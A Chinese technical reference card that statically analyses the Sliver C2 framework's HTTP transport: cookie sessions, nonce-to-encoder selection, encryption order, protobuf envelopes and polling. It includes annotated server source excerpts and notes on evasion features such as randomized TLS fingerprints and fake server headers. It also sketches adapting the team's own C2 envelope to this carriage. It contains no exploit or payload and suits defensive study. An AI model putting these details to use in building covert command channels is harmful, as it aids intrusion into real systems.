# Sliver HTTP C2 会话与信封编解码
语言/运行时：Go 1.21+（本卡辅助单元仅标准库；静态对照的 Sliver 服务端与植入体为 Go，其 `go.mod` 声明 `go 1.27.3`） ｜ 平台与架构：Linux/Windows/macOS（Go 跨平台；辅助单元只绑定本机回环；Sliver HTTP(S) 监听源码平台无关） ｜ 依赖与版本：辅助单元无第三方模块；上游固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819` 使用 `github.com/gorilla/mux v1.8.1`、`google.golang.org/protobuf`、`filippo.io/age v1.3.1` 等（见 [go.mod](../../Sliver源码架构/上游原文/sliver/go.mod)） ｜ 前提与权限：仅授权隔离靶场或本机；辅助单元只允许监听 `127.0.0.1` 或 `::1` 的高位临时端口，不启动 Sliver、不连接外部主机、不执行载荷；绑定 1024 以下端口需管理员/root ｜ 动作：对照 `server/c2/http.go`、`server/c2/envelope_reader.go`、`server/encoders/encoders.go`，说明 HTTP 处理入口→请求体读取与解码→解密→protobuf 解包→任务处理→响应写入的链路，并给出纯标准库校验单元 ｜ 占位符：`<C2_HOST>`（默认 `127.0.0.1`）、`<C2_PORT>`（默认 `8443`）、`<URI>`（默认 `/api/v1`）、`<ENCODER_KEY>`（本卡新增，64 位小写十六进制，仅运行时注入）；`<AUTH_TOKEN>` 不适用于本卡 ｜ 证据状态：文档核对

## 用途与 Sliver HTTP C2 协议要点

本卡用于离线理解 Sliver HTTP(S) C2 的会话建立、nonce 选编码器、请求体解码与解密、`Envelope` 解包、任务分发和响应写回，并为自研控制通道卡（R-C2X-04 等）提供线缆形态对照与一个可独立编译的 Go 1.21+ 辅助校验单元。上游事实以库内归档源码为准：服务端 HTTP 处理在 [server/c2/http.go](../../Sliver/server/c2/http.go)（923 行），socket 大信封读取在 [server/c2/envelope_reader.go](../../Sliver/server/c2/envelope_reader.go)（69 行），编码器编号与 nonce 取模在 [server/encoders/encoders.go](../../Sliver/server/encoders/encoders.go)（328 行），默认 HTTP profile 在 [server/configs/http-c2.go](../../Sliver/server/configs/http-c2.go)（498 行），消息定义在 [sliverpb/sliver.proto](../../Sliver/protobuf/sliverpb/sliver.proto)（第 31–39 行）。客户端对照在 [httpclient.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/httpclient.go)（716 行）与 [gohttp.go](../../Sliver源码架构/上游原文/sliver/implant/sliver/transports/httpclient/gohttp.go)（149 行），连接队列与处理器表在 [core/connnection.go](../../Sliver源码架构/上游原文/sliver/server/core/connnection.go)（注意文件名原文拼写为 `connnection.go`）与 [server/handlers/handlers.go](../../Sliver源码架构/上游原文/sliver/server/handlers/handlers.go)（第 237–255 行）。以上同属 BishopFox/sliver 固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`，GPL-3.0，库内取得日期 2026-12-20（见 [上游原文 README](../../Sliver源码架构/上游原文/README.md)）。**本卡只作静态核对，未编译或运行 Sliver 服务端、客户端与植入体；辅助单元只在本机回环做离线自检。**

### 调用链与“readEnvelope”命名差异

需求行把服务端链路写作“HTTP 处理入口 → readEnvelope → 解密/解压 → protobuf 解包 → 任务处理 → 写响应”。核对固定提交后需要先说明命名差异：**服务端 HTTP 路径中不存在名为 `readEnvelope` 的函数**，该位置由 `readReqBody`、`decodeReqBodyWithMaxLen` 与 `proto.Unmarshal` 承担（`http.go:691-703,768-799`）；`readSocketEnvelopeData`（`envelope_reader.go:18-69`）只被 mTLS、WireGuard 的 socket 读取调用（`mtls.go:398`、`wireguard.go:513`）；`ReadEnvelope` 是植入体客户端的方法（`httpclient.go:437-494`）。下文的“读取阶段”指服务端这两条读取/解码函数的组合，不把客户端方法或 socket 辅助函数当成服务端 HTTP 入口。

| 链路阶段 | 服务端实现（`Sliver/server/c2/http.go` 等） | 客户端对应（`httpclient.go`） | 要点 |
| --- | --- | --- | --- |
| HTTP 处理入口 | `router` 第 368–383 行；`mainHandler` 第 539–550 行；中间件 `loggingMiddleware`、`DefaultRespHeaders` 第 456–510 行 | `newHTTPRequest` 第 248–321 行 | 任意路径 `/...` 的 GET/POST 都进 `mainHandler`；先记访问日志、注入 profile 或全局默认响应头 |
| 会话识别 | `getHTTPSession` 第 866–881 行；`HTTPSessions` 第 94–131 行 | `Jar`（`gohttp.go:116-149`） | 服务端遍历请求 Cookie，只用 `cookie.Value` 查表，不校验 Cookie 名；连接 `Done` 即 `RemoveIf` 并视为无会话 |
| 匿名分支 | `anonymousHandler` 第 579–590 行 | `SessionInit`、`establishSessionID` 第 180–198、372–434 行 | `getEncoder(req.URL, nil)` 以 `NonceQueryLength=0` 扫描 nonce；成功进 `startSessionHandler`，失败进 `stagerHandler`（第 828–864 行）再回退 `defaultHandler` |
| 已认证分支 | `authenticatedHandler` 第 552–577 行 | `WriteEnvelope`、`ReadEnvelope`、`CloseSession` 第 497–556、437–494、567–609 行 | 按会话所属 profile 用 `NonceQueryLength` 找编码器；找不到编码器即 `closeHandler`（第 814–825 行）；POST 入 `sessionHandler`，GET 入 `pollHandler` |
| 请求体读取（“readEnvelope”对应阶段） | `startSessionHandler` 第 595–609 行；`readReqBody` 第 768–792 行 | `WriteEnvelope` 第 501–523 行 | 匿名读上限 `DefaultMaxUnauthBodyLength=8 MiB`，已认证读上限 `DefaultMaxBodyLength=2 GiB`，均用 `io.LimitedReader`；超限不报错而是截断到上限后交给解码 |
| 解码与解压 | `decodeReqBodyWithMaxLen` 第 794–799 行；`encoder.Decode` / `LimitedDecoder.DecodeWithMaxLen` | `encoder.Encode` 第 522 行；`ReadEnvelope` 第 470 行 `encoder.Decode` | 客户端的顺序是 protobuf 序列化 → 会话加密 → 编码（含 gzip 压缩）；服务端逆序：解码（含解压）→ 解密 → 解包。解压属于编码器 `Decode` 的一部分，不是服务端单独一步 |
| 解密与 protobuf 解包 | `CipherCtx.Decrypt` 第 785 行；`proto.Unmarshal(plaintext, envelope)` 第 697–703 行 | `SessionCtx.Encrypt`/`Decrypt` 第 511、478 行；`proto.Unmarshal` 第 483 行 | 信封是 `sliverpb.Envelope{ID, Type, Data, UnknownMessageType}`；解包或解密失败都回退 `defaultHandler`（静态站或 404） |
| 任务处理与写响应 | `sessionHandlerWithHandlers` 第 681–727 行 | `WriteEnvelope` 第 549–554 行 | `Envelope.ID != 0` → `DeliverResponse`；否则按 `Envelope.Type` 查 handler，返回的 `respEnvelope` 投到 `ImplantConn.Send` 供轮询取走；POST 最终只写 `202 Accepted` 空体 |
| 轮询与关闭 | `pollHandler` 第 729–766 行；`closeHandler` 第 814–825 行 | `ReadEnvelope` 第 451–493 行；`CloseSession` 第 584–604 行 | GET 无待发信封时等到随机超时（第 801–812 行）回 `204` 空体；有信封则 protobuf 序列化 → 加密 → 编码 → `200`；携带无有效 nonce 的已认证请求会被当作关闭（`202`） |

### 会话、nonce 与编码器

- **会话 ID**：`newHTTPSessionID` 取 16 字节 `crypto/rand` 随机数并转 32 位小写十六进制（`http.go:890-895`）；`HTTPSession` 字段为 `ID`、`ImplantConn`、`CipherCtx`、`Started`、`C2Profile`（第 85–91 行）。`addHTTPSession` 另起 goroutine 监听 `ImplantConn.Done()`，用 `RemoveIf` 只删除“同一指针”的会话，避免误删复用同一 ID 的新会话（第 120–143 行）。客户端把它当作不透明字符串保存（`httpclient.go:429`）。
- **Cookie 绑定**：握手响应 `http.SetCookie` 设置 `Name`（`getCookieName` 从 profile 的 `Cookies` 列表随机取，默认 profile 列表在 `http-c2.go:236-318`）、`Value=httpSession.ID`、`Secure:false`、`HttpOnly:true`、`Domain=ServerConf.Domain`，未设 `MaxAge`/`Expires`/`SameSite`（`http.go:665-671`）。关闭时 `closeHandler` 把请求里所有 Cookie 以 `MaxAge=-1` 回写（第 816–819 行）。
- **nonce 提取**：`getNoncesFromURL(reqURL, length)` 先遍历查询参数：参数名长度等于 `length`（或 `length==0` 表示匿名不限）时，对 `values[0]` 取 `digitsOnly` 后 `strconv.ParseUint(..., 10, 64)`，失败则跳过；再按 `/` 切路径，对每段同样取数字后解析；两类候选全部追加，无候选才返回 `ErrMissingNonce`（第 389–418 行）。注意查询参数来自 map，匿名场景下同一 URL 带多个参数时其遍历顺序不保证。
- **编码器选择**：`getEncoder` 依次尝试候选 nonce，返回第一个 `encoders.EncoderFromNonce` 不报错的结果，全失败返回 `"no encoder found"`（第 420–444 行）；`EncoderFromNonce(nonce)` 计算 `nonce % 65537`，为 0 时返回 `NoEncoder`，否则查 `EncoderMap`，未命中报 `invalid encoder id`（`encoders.go:254-264`，`EncoderModulus=65537`、`MaxN=9999999` 在第 42–48 行）。`digitsOnly` 用 `unicode.IsDigit` 保留数字字符（`http.go:446-454`）；非 ASCII 数字会在 `ParseUint` 处失败而成为无效候选。
- **编码器编号不是固定常量**：`Base64EncoderID`、`HexEncoderID`、`GzipEncoderID` 等在包初始化时调用 `SetupDefaultEncoders(name)`，按名称查数据库 `resource_id` 表，不存在则用 `GetRandomID()` 生成并 `SaveResourceID`（`encoders.go:65-103`）。因此同一个编码器在不同 Sliver 数据库里的编号可能不同，抓包不能假定“某个 nonce 取模值恒等于 gzip”。辅助单元里的固定编号只是演示值。
- **客户端生成 nonce**：`RandomEncoder` 取随机编码器编号 `encoderID`，nonce 为 `randomUint64(MaxN)*EncoderModulus + encoderID`（`encoders.go:266-281`）。`NonceQueryArgument` 把 nonce 写成十进制串后随机插入 0–2 个 `NonceQueryArgChars` 字符（默认 `a-z`，`http-c2.go:152`）；默认 `NonceMode: "UrlParam"` 时再生成 `NonceQueryLength` 长（默认 1）的随机参数名并用 `uri.Query()` + `values.Encode()` 写回 `RawQuery`（`httpclient.go:200-231`）；另一模式则把 nonce 插入随机路径段并保留扩展名（第 220–229 行）。注意 `OTPQueryArgument`（第 233–246 行）另加 2 字符参数，但本快照 HTTP 客户端的 `WriteEnvelope`/`ReadEnvelope`/`establishSessionID` 只调用 `NonceQueryArgument`，未见 OTP 调用点。
- **默认 profile 取值**：`NonceQueryArgChars: "abcdefghijklmnopqrstuvwxyz"`、`NonceQueryLength: 1`、`NonceMode: "UrlParam"`、`Extensions: []string{"js", "", "php"}`、`Min/MaxPathGen: 2/4`、`Min/MaxPathLength: 2/4`、`Min/MaxFileGen: 2/4`（`http-c2.go:148-167`）；服务端响应头默认只有 `GET` 的 `Cache-Control: no-store, no-cache, must-revalidate`（第 170–183 行）。上游文档 [HTTPS C2.md](../../Sliver/docs/sliver-docs/pages/docs/md/HTTPS%20C2.md) 描述的 `.woff`=Stager、`.js`=长轮询、`.html`=密钥交换、`.php`=会话、`.png`=关闭，以及查询参数名固定为 `_`，是设计说明；固定提交的客户端实际每次随机选路径段与扩展名、随机参数名，以源码为准。
- **`util/encoders` 未随库内快照归档**：库内没有 `util/encoders` 与 `cryptography` 目录（库内 `Sliver/` 归档了 `server/c2`、`server/configs`、`server/encoders`、`client`、`docs`、`protobuf` 等目录；`上游原文/sliver/` 归档了 `implant/sliver/transports/httpclient`、`server/core`、`server/handlers` 等）。因此 Base64 的具体字母表、gzip 编码器的头部/等级、`LimitedDecoder.DecodeWithMaxLen` 是否在上限处截断或报错，只能标为 **待核实**；本卡辅助单元改用 Go 标准库编码器，不声称与 Sliver 字节兼容。

### 信封、加解密与响应分帧

- **信封结构**：`Envelope` 有四个字段：`int64 ID = 1`（请求/响应关联）、`uint32 Type = 2`（消息类型）、`bytes Data = 3`、`bool UnknownMessageType = 4`（植入体不理解消息类型时置位）（`sliver.proto:31-39`）。按 protobuf 官方编码文档，字段以 `varint` 键 `(field_number << 3) | wire_type` 开头；已知字段的编码顺序不保证、解析器必须能接受任意顺序并跳过未知字段。`Data` 是长度前缀（wire type 2）字节串。
- **握手**：客户端 `SessionInit` 生成随机对称密钥，装进 `HTTPSessionInit{Key}` protobuf，经 `AgeKeyExToServer` 封装后由 `establishSessionID` 用随机编码器做第一次 POST（`httpclient.go:180-198,372-434`）；服务端 `startSessionHandler` 读取并解码请求体（匿名上限 8 MiB），长度不足 32 字节即回退；前 32 字节作为公钥摘要查 `ImplantBuildByPublicKeyDigest`，再用 `AgeKeyExFromImplant(serverKeyPair.Private, implantBuild.PeerPrivateKey, data[32:])` 解出 `data[32:]`，`proto.Unmarshal` 成 `HTTPSessionInit`，`KeyFromBytes(sessionInit.Key)` 构造 `CipherContext`（`http.go:610-652`）。失败分支：读体/解码失败、长度不足、摘要查不到、配置查不到、Age 解密失败、加密失败都回退 `defaultHandler`；`HTTPSessionInit` 反序列化失败或密钥长度不合法处只记日志并返回（无响应体），见第 639–651 行。
- **会话 ID 回传**：服务端用新会话密钥加密 `[]byte(httpSession.ID)`（第 658 行），用同一编码器 `Encode` 后写出 200 响应体（第 673–674 行）；客户端 `encoder.Decode` → `SessionCtx.Decrypt` 得到会话 ID 字符串（`httpclient.go:415-429`）。应答没有单独的握手长度或版本字段。
- **加解密算法**：[Transport Encryption.md](../../Sliver/docs/sliver-docs/pages/docs/md/Transport%20Encryption.md) 说明 HTTP/DNS 传输在应用层使用会话密钥与 ChaCha20Poly1305，并把消息与会话 ID 关联、每侧保存密文 SHA-256 以拒收重放；这些说法来自官方文档，`cryptography` 包未归档，具体 nonce 长度、AAD 构造与防重放实现 **待核实**。辅助单元以 AES-256-GCM（AAD=会话 ID 字节串）代替，并把 32 字节 `CSKF_ENCODER_KEY` 当会话密钥，仅演示“先加密再编码、先解码再解密”的顺序，**不能与真实 Sliver 互通**。
- **POST 请求与响应**：`WriteEnvelope` 依次 `proto.Marshal` → `SessionCtx.Encrypt` → `RandomEncoder` 选编码器 → `encoder.Encode` → POST；只有 `202 Accepted` 视为成功（其余返回 `ErrStatusCodeUnexpected`），响应体被 `drainAndCloseHTTPResponse` 读完丢弃（`httpclient.go:497-556`）；服务端 `sessionHandlerWithHandlers` 成功后仅 `resp.WriteHeader(http.StatusAccepted)`，不带响应体（`http.go:726`）。
- **GET 轮询与响应**：`pollHandler` 在 `ImplantConn.Done()`（移除会话返回）、`<-ImplantConn.Send`（取出信封；`nil` 直接返回）、`<-req.Context().Done()`（客户端挂断返回）、`<-time.After(getServerPollTimeout())`（写 `204` 空体）之间选择；`getServerPollTimeout` 在 `[LongPollTimeout, LongPollTimeout+LongPollJitter]` 间均匀取整，低于 `minPollTimeout=1s` 时取 1s，默认二者均为 1 秒（`http.go:729-766,801-812`）。有信封时 `proto.Marshal` → `CipherCtx.Encrypt`（失败则密文置空并记错误）→ `noCacheHeader` → `encoder.Encode` → 先 `WriteHeader(200)` 再 `Write`（第 747–756 行）。客户端 `ReadEnvelope` 对 `204` 返回 `(nil, nil)`、`200` 解码→解密→反序列化、`403` 报 `"invalid session"`、其他状态报 `ErrStatusCodeUnexpected`（`httpclient.go:458-493`）。**服务端当前并不返回 403**，该分支是客户端为其他版本或代理保留的兼容路径。
- **`noCacheHeader` 的时序问题**：`pollHandler` 在 `resp.WriteHeader(http.StatusOK)`（第 747 行）或 `WriteHeader(http.StatusNoContent)`（第 762 行）之后才调用 `s.noCacheHeader(resp)`（第 754、763 行）。按 Go `net/http` 官方 `ResponseWriter` 文档，“在 WriteHeader 之后修改 Header 不生效”，因此这两条轮询响应上的 `Cache-Control` 实际可能只来自 `DefaultRespHeaders` 中间件（已认证会话命中 profile 时用 profile 头，匿名用全局 `HTTPDefaults`，`http.go:471-506`）。握手与默认站点路径没有先写状态码，`noCacheHeader` 生效。
- **响应分帧**：服务端不显式设置 `Content-Length` 或 `Transfer-Encoding`。按 Go `net/http` 官方 `ResponseWriter.Write` 文档，若未设 `Content-Type` 会自动补，若写入总量只有几 KB 且未调用 `Flush` 会自动加 `Content-Length`；`chunkWriter` 注释说明分块模式下会条件性写 chunk 头。因此小响应（如握手回的 32 字节会话 ID 密文）通常带 `Content-Length`，而较大的 `pollHandler` 信封响应在 HTTP/1.1 下走 `Transfer-Encoding: chunked`；`TLSNextProto` 为空 map 禁用了 HTTP/2，监听器只按 HTTP/1.1 分帧（`http.go:195-202`）。HTTP/1.1 规范（RFC 9112）规定带 `Transfer-Encoding` 的消息不得再带 `Content-Length`（§6.2），`204` 响应不得带 `Transfer-Encoding`（§6.1）。`https://pkg.go.dev/net/http` 页面抓取时在 `type Header` 处截断，上述 `ResponseWriter`/`chunkWriter` 原文改从 Go 源码 `server.go` 核对。
- **大信封的 socket 路径**：`readSocketEnvelopeData` 在长度不超过 `inMemoryLimit`（调用方传 `socketEnvelopeDiskSpoolThreshold=64 MiB`）时一次 `io.ReadFull` 分配；超过时用 `os.CreateTemp("", "sliver-envelope-*")` 建临时文件，按 `socketEnvelopeReadChunkSize=1 MiB` 分块读入并写盘，`Seek(0, io.SeekStart)` 后再整段读回内存，`defer` 关闭并删除临时文件（`envelope_reader.go:8-69`）。注意“分块”只限制峰值栈/堆缓冲，最终仍按 `dataLength` 分配完整切片；HTTP 路径不使用它，而是 `io.LimitedReader` + 编码器限长解码。
- **TLS 外观**：未配置证书时 `getHTTPSConfig` 为 `Domain`（为空用 `localhost`）生成自签 RSA 证书；`RandomizeJARM` 为真时把 `MinVersion` 在 TLS 1.0/1.1/1.2 间随机（case 0/1 `fallthrough` 到 TLS 1.1，case 2 TLS 1.1，default TLS 1.0），随机打乱 22 个 cipher suite 后截取 8 个以上，并保证至少含一个现代 RSA ECDHE 套件；为假时用 `tls.Config{Certificates: ...}` 的 Go 默认值（`http.go:240-343`）。`RandomVersionHeaders` 默认 `false`，为真时 `Server` 头从 `Apache/2.4.x (Unix)` 或 `nginx/1.x.y (Ubuntu)` 中随机（`http.go:158-168,482-485`）。

### 与 D03/D04 的差异及占位符

[协议与帧格式约定.md](../协议与帧格式约定.md) 的 D03 自研信封是紧凑 UTF-8 JSON 字段 `v,type,sid,tid,seq,total,enc,ts,data,rc,err`，外层是 4 字节大端长度前缀帧；D04 的认证用 `<AUTH_TOKEN>` 头。**Sliver HTTP C2 与 D03/D04 不兼容**：它用 protobuf 二进制 `Envelope`，没有 `v/sid/tid/seq/total/ts/rc/err` 字段；会话标识是服务端生成的 32 位十六进制 Cookie 值而不是 16 位十六进制 `sid`；请求体先会话密钥加密再编码（可再 gzip 压缩），没有独立 JSON 头与“密文内 rc”的统一约定；认证依赖 Cookie 会话而非令牌头。因此本卡不复用 D03 字段，只在配置注入、日志、退出码三方面按 [公共约定.md](../../../../../项目文档/代码卡组装/公共约定.md)（D02）与 [数据契约.md](../../../../../项目文档/数据契约.md) 执行：

- **占位符**：`<C2_HOST>`、`<C2_PORT>`、`<URI>` 沿用 D02 §2.6 的类型、默认值（`127.0.0.1`、`8443`、`/api/v1`）、环境变量（`CSKF_C2_HOST`、`CSKF_C2_PORT`、`CSKF_URI`）与校验规则。`<ENCODER_KEY>` 是本卡新增项：类型 32 字节密钥的十六进制串，无默认值（必须由运行时注入），JSON 字段 `encoder_key`，环境变量 `CSKF_ENCODER_KEY`，要求恰好 64 位小写十六进制；它只用于辅助单元的演示加密，不是 Sliver 的 Age 密钥或真实会话密钥，不得写入源码、文档或提交记录。`<AUTH_TOKEN>` 在本卡不适用，不实现 D04 的认证头。D02 第 2 节与 D18 术语表的登记由维护者合并，本任务不改其他文件。辅助单元另读取 `CSKF_LOG_LEVEL`（默认 `INFO`，取值 `DEBUG/INFO/WARN/ERROR`）。
- **退出码与短码**（D02 §3）：`0` 成功（`E_OK`）；`1` 参数或配置错误（`E_ARG`）；`2` 监听绑定失败（`E_NET`）；`3` 密钥格式错误或自检断言失败（`E_VERIFY`）；`4` 无权限绑定（`E_PERM`）。Sliver 服务端自身不定义这套结果码，它是本卡辅助单元按 D02 补出的约定。
- **日志**（D02 §4）：每行一个 JSON 对象，字段 `ts`（UTC 毫秒 RFC3339）、`level`、`component`（`sliver-http-demo`）、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`。Sliver HTTP 会话 ID 是 32 位十六进制，不符合 D02 的 16 位 `session_id`，因此 `session_id` 固定写 `""`、`task_id` 固定写 `""`，另加扩展字段 `sliver_session_id` 记录 32 位会话 ID；不打印 Cookie 头原文、`Authorization`、请求头集合、请求体、载荷、密钥或令牌。
- **若要把 D03 信封适配到 Sliver 风格 HTTP 承载**（只作映射设计，不代表现有 Sliver 兼容）：把 D03 JSON 信封序列化为字节后作为 `Envelope.Data`（`Type` 用自定义映射值），外层仍用 protobuf 的 `varint` tag 与 LEN 前缀；会话 ID 维护 `sid ↔ 32 位会话 ID` 映射并在日志回显完整 `sid`；请求仍走 nonce+编码器+会话加密，但不要把 `Envelope.ID` 当 D03 的 `tid`；分块判断用实际响应是否 `chunked`，不要假设固定长度。

## 上游关键代码摘录

以下摘录均来自库内归档的固定提交 `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819`（GPL-3.0，取得 2026-12-20），只保留解释本卡所需片段并在行间插入 `// 注：` 中文注（代码行本身未改写，省略处用 `// …（省略）` 标出）；完整上下文请打开对应相对链接与行号。摘录不是可编译整体，不随本卡构建。

第一段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 71–78、85–143 行的超时/长度常量、`HTTPSession` 数据结构与会话生命周期管理，说明会话表如何绑定植入体连接并避免误删同 ID 新会话：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 71–78、85–143 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
const (
	DefaultMaxBodyLength       = 2 * 1024 * 1024 * 1024 // 2Gb
	DefaultMaxUnauthBodyLength = 8 * 1024 * 1024        // 8Mb
	DefaultHTTPTimeout         = time.Minute
	DefaultLongPollTimeout     = time.Second
	DefaultLongPollJitter      = time.Second
	minPollTimeout             = time.Second
)
// 注：已认证 POST 与轮询读体上限 2 GiB；匿名握手读体上限 8 MiB；HTTP 读写/空闲超时 1 分钟；轮询等待 1s 起。

// HTTPSession - Holds data related to a sliver c2 session
type HTTPSession struct {
	ID          string
	ImplantConn *core.ImplantConnection
	CipherCtx   *cryptography.CipherContext
	Started     time.Time
	C2Profile   string
}

// HTTPSessions - All currently open HTTP sessions
type HTTPSessions struct {
	active map[string]*HTTPSession
	mutex  *sync.RWMutex
}

// Add - Add an HTTP session
func (s *HTTPSessions) Add(session *HTTPSession) {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	s.active[session.ID] = session
}

// Get - Get an HTTP session
func (s *HTTPSessions) Get(sessionID string) *HTTPSession {
	s.mutex.RLock()
	defer s.mutex.RUnlock()
	return s.active[sessionID]
}

// Remove - Remove an HTTP session
func (s *HTTPSessions) Remove(sessionID string) {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	delete(s.active, sessionID)
}

// RemoveIf removes sessionID only when it still names the expected transport
// session. A delayed Done watcher must never delete a newer session that reused
// the same identifier.
func (s *HTTPSessions) RemoveIf(sessionID string, expected *HTTPSession) bool {
	s.mutex.Lock()
	defer s.mutex.Unlock()
	if s.active[sessionID] != expected { // 注：按指针比较，不按字符串
		return false
	}
	delete(s.active, sessionID)
	return true
}

// addHTTPSession publishes a transport session and binds its lifetime to the
// underlying implant connection. Core rejection paths close ImplantConn; the
// transport entry must disappear at the same boundary so a stale cookie cannot
// keep dispatching envelopes after authorization cleanup.
func (s *SliverHTTPC2) addHTTPSession(session *HTTPSession) {
	s.HTTPSessions.Add(session)
	go func() {
		<-session.ImplantConn.Done() // 注：连接关闭即移除会话
		s.HTTPSessions.RemoveIf(session.ID, session)
	}()
}
```
条件：仅用于静态对照固定提交源码，需保留 GPL-3.0 许可与出处；不把摘录编译或部署到非授权环境。
检测/噪声：静态源码不产生流量；会话表键是 32 位十六进制随机 ID，抓包可见其出现在 Cookie 值与握手响应密文中，但服务端调试日志 `Started new session with http session id: %s`（第 656 行）会明文记录该 ID，属于敏感日志噪声。
第二段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 170–179、195–202、368–387、456–510 行的 Cookie 名选择、`http.Server` 配置、路由、`noCacheHeader` 与两个中间件，说明响应头在进入业务 handler 前如何被注入、HTTP/2 为何被禁用：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 170–179、195–202、368–387、456–510 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func (s *SliverHTTPC2) getCookieName(c2ConfigName string) string {
	httpC2Config, err := db.LoadHTTPC2ConfigByName(c2ConfigName)
	if err != nil {
		httpLog.Errorf("Failed to retrieve c2 profile %s", err)
		return "SESSIONID"
	}
	cookies := httpC2Config.ServerConfig.Cookies
	index := util.Intn(len(cookies))
	return cookies[index].Name // 注：默认 profile 的 Cookies 列表见 configs/http-c2.go:236-318
}

// 注：StartHTTPListener 内构造的 http.Server（第 195–202 行）——TLSNextProto 为空 map 禁用 HTTP/2
	server.HTTPServer = &http.Server{
		Addr:         fmt.Sprintf("%s:%d", req.Host, req.Port),
		Handler:      server.router(),
		WriteTimeout: DefaultHTTPTimeout,
		ReadTimeout:  DefaultHTTPTimeout,
		IdleTimeout:  DefaultHTTPTimeout,
		TLSNextProto: make(map[string]func(*http.Server, *tls.Conn, http.Handler)),
	}

func (s *SliverHTTPC2) router() *mux.Router {
	router := mux.NewRouter()
	c2Configs := s.loadServerHTTPC2Configs()
	s.c2Config = c2Configs.Configs
	if s.ServerConf.LongPollTimeout == 0 {
		s.ServerConf.LongPollTimeout = int64(DefaultLongPollTimeout)
		s.ServerConf.LongPollJitter = int64(DefaultLongPollJitter)
	}

	router.HandleFunc("/{rpath:.*}", s.mainHandler).Methods(http.MethodGet, http.MethodPost) // 注：所有路径只收 GET/POST

	router.Use(loggingMiddleware)  // 注：先记访问日志（完整 RequestURI 与 UA）
	router.Use(s.DefaultRespHeaders) // 注：再注入 profile 或全局默认响应头

	return router
}

func (s *SliverHTTPC2) noCacheHeader(resp http.ResponseWriter) {
	resp.Header().Add("Cache-Control", "no-store, no-cache, must-revalidate")
}

func loggingMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(resp http.ResponseWriter, req *http.Request) {
		accessLog.Infof("%s - %s - %v", getRemoteAddr(req), req.RequestURI, req.Header.Get("User-Agent")) // 注：记录完整 RequestURI（含查询串）与 UA
		next.ServeHTTP(resp, req)
	})
}

// DefaultRespHeaders - Configures default response headers
func (s *SliverHTTPC2) DefaultRespHeaders(next http.Handler) http.Handler {
	return http.HandlerFunc(func(resp http.ResponseWriter, req *http.Request) {
		var (
			profile *clientpb.HTTPC2Config
			err     error
		)

		// Check if the requests matches an existing session
		httpSession := s.getHTTPSession(req)
		if httpSession != nil {
			// find correct c2 profile
			profile, err = db.LoadHTTPC2ConfigByName(httpSession.C2Profile)
			if err != nil {
				httpLog.Debugf("Failed to resolve http profile %s", err)
				return // 注：profile 查不到时直接返回，不写响应
			}
		}

		if profile != nil {
			if s.c2Config[0].ServerConfig.RandomVersionHeaders {
				resp.Header().Set("Server", s.getServerHeader()) // 注：默认 RandomVersionHeaders=false
			}
			for _, header := range s.c2Config[0].ServerConfig.Headers {
				if 0 < header.Probability && header.Probability < 100 {
					roll := util.Intn(99) + 1
					if header.Probability < int32(roll) {
						continue
					}
				}
				resp.Header().Set(header.Name, header.Value)
			}
		} else {
			// for anonymous requests user server-wide defaults
			for _, header := range serverConfig.HTTPDefaults.Headers {
				if 0 < header.Probability && header.Probability < 100 {
					roll := util.Intn(99) + 1
					if header.Probability < int32(roll) {
						continue
					}
				}
				resp.Header().Set(header.Name, header.Value)
			}
		}

		next.ServeHTTP(resp, req)
	})
}
```
条件：只读对照 Go 与 `gorilla/mux` 源码；不在非授权环境复现该中间件或对外监听。
检测/噪声：已认证会话响应头取自 profile（默认仅 `Cache-Control: no-store, no-cache, must-revalidate`，且仅在 GET 方法配置）；匿名请求取全局 `HTTPDefaults`；响应头注入发生在业务写状态码之前，而 `pollHandler` 内再次调用 `noCacheHeader` 在写状态码之后可能不生效；`RandomVersionHeaders` 开启时 `Server` 值每次随机。
第三段摘录 [server/c2/http.go](../../Sliver/server/c2/http.go) 第 389–454 行的 `getNoncesFromURL`、`getEncoder`、`digitsOnly`，说明 nonce 如何从查询参数与路径段提取、如何按 `nonce % 65537` 选定编码器：
```go
// 摘自 ../../Sliver/server/c2/http.go 第 389–454 行（提交 42770b9b…，GPL-3.0；中文 // 注为补写）
func getNoncesFromURL(reqURL *url.URL, length int32) ([]uint64, error) {
	qNonce := ""
	nonces := []uint64{}
	for arg, values := range reqURL.Query() { // 注：map 遍历顺序不保证
		if len(arg) == int(length) || int(length) == 0 { // 注：匿名时 length=0 匹配任意参数名
			qNonce = digitsOnly(values[0])
			nonce, err := strconv.ParseUint(qNonce, 10, 64)
			if err != nil {
				continue
			}
			nonces = append(nonces, nonce)
		}
	}

	for _, segment := range strings.Split(reqURL.Path, "/") {
		qNonce = digitsOnly(segment)
		nonce, err := strconv.ParseUint(qNonce, 10, 64)
		if err != nil {
			continue
		}
		nonces = append(nonces, nonce) // 注：路径段中的纯数字候选追加在查询参数候选之后
	}

	if len(nonces) == 0 {
		httpLog.Warn("Nonce not found in request")
		return []uint64{}, ErrMissingNonce
	}

	return nonces, nil
}

func getEncoder(reqURL *url.URL, c2config *clientpb.HTTPC2Config) (sliverEncoders.Encoder, error) {
	var (
		err    error
		nonces []uint64
	)

	if c2config != nil {
		nonces, err = getNoncesFromURL(reqURL, c2config.ImplantConfig.NonceQueryLength)
	} else {
		// anonymous handler calling, we don't know the expected nonce length
		nonces, err = getNoncesFromURL(reqURL, 0)
	}

	if err != nil {
		return nil, fmt.Errorf("no encoder found")
	}

	for _, nonce := range nonces {
		_, encoder, err := encoders.EncoderFromNonce(nonce) // 注：返回第一个取模后能查到编码器的 nonce
		if err == nil {
			return encoder, nil
		}
	}
	return nil, fmt.Errorf("no encoder found")
}

func digitsOnly(value string) string {
	var buf bytes.Buffer
	for _, char := range value {
		if unicode.IsDigit(char) { // 注：Unicode 数字都保留，非 ASCII 数字随后被 ParseUint 拒绝
			buf.WriteRune(char)
		}
	}
	return buf.String()
}
```
